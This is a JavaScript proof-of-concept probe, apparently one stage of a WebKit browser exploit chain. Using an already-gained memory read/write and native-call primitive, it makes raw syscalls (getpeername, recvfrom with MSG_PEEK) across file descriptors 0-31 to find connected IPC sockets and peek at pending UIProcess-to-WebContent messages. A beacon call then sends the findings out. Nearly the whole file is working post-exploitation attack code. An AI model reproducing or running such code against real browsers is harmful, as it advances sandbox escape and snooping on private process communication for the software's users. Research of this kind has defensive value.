// probe462 — same-run identify (getpeername) + peek (recvfrom) fds 0..31.
// probe461's all=-1 hid the per-fd errno. getpeername returns 0 only for a
// connected socket; then recvfrom(MSG_PEEK|MSG_DONTWAIT) on the identified fds
// shows pending UIProcess->WebContent IPC without consuming it.
// Rounds: 0 trigger+sleep | 1 getpeername 0..31 | 2 peek 0..31 | 3 summary
const SYS = { getpeername: 31, recvfrom: 29, nanosleep: 240 };
const N = 32, MSG_PEEK = 0x2, MSG_DONTWAIT = 0x80;
let sas = 0, lens = 0, bufs = [], ts = 0;
let grets = [], prets = [], hexes = [];
function poc_prepare() {
  sas = malloc(N * 0x80); lens = malloc(N * 4); ts = malloc(16);
  write64(ts, 0n); write64(ts + 8, 100000000n);
  for (let i = 0; i < N; i++) { write32(lens + i * 4, 0x80); write32(sas + i * 0x80, 0); bufs.push(malloc(0x200)); }
  try {
    if (typeof window !== 'undefined') {
      window.find('A');
      try { const s = window.getSelection(); if (s && document.body) s.selectAllChildren(document.body); } catch (e) {}
      window.focus(); window.blur(); window.scrollBy(0, 1);
    }
  } catch (e) {}
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [ts, 0], tag: 'wait' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    const c = [];
    for (let i = 0; i < N; i++) c.push({ rax: SYS.getpeername, address: t.syscall_wrapper, args: [i, sas + i * 0x80, lens + i * 4], tag: 'g' + i });
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  if (R === 2) {
    const c = [];
    for (let i = 0; i < N; i++) {
      for (let k = 0; k < 0x200; k++) write8(bufs[i] + k, 0);
      c.push({ rax: SYS.recvfrom, address: t.syscall_wrapper, args: [i, bufs[i], 0x200, MSG_PEEK | MSG_DONTWAIT, 0, 0], tag: 'p' + i });
    }
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) return false;
  if (R === 1) { for (let i = 0; i < N; i++) grets[i] = n(v[1 + i]); return false; }
  if (R === 2) {
    for (let i = 0; i < N; i++) {
      prets[i] = n(v[1 + i]);
      let h = '';
      try { if (prets[i] > 0) h = hex_bytes(read_memory(bufs[i], Math.min(prets[i], 0x30), 'pk')); } catch (e) {}
      hexes[i] = h;
    }
    return false;
  }
  const parts = [];
  for (let i = 0; i < N; i++) if (grets[i] === 0) parts.push(`${i}:peek=${prets[i]}${hexes[i] ? ':' + hexes[i] : ''}`);
  beacon('P462', `sock=${parts.join(',') || 'none'}|g=${grets.join(',')}`);
  return false;
}
function poc_finish() {}
